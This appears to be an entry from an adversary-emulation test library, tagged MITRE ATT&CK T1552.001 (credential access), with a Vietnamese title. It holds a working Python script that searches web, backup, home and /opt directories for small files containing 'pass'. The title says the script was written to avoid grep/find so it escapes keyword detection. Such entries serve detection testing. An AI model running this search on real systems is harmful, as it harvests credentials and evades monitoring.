# id: H-T1552.001-python-cred-scan
# attack: T1552.001
# tactic: credential-access
# name: Lục mật khẩu bằng script Python (không dùng grep/find, dòng lệnh không có từ khoá nào)
# executor: victim-user
python3 - <<'PY'
import os
for top in ("/var/www", "/var/backups", "/home", "/opt"):
    for d, _, fs in os.walk(top):
        for f in fs:
            p = os.path.join(d, f)
            try:
                if os.path.getsize(p) < 65536 and b"pass" in open(p, "rb").read().lower():
                    print(p)
            except OSError:
                pass
PY
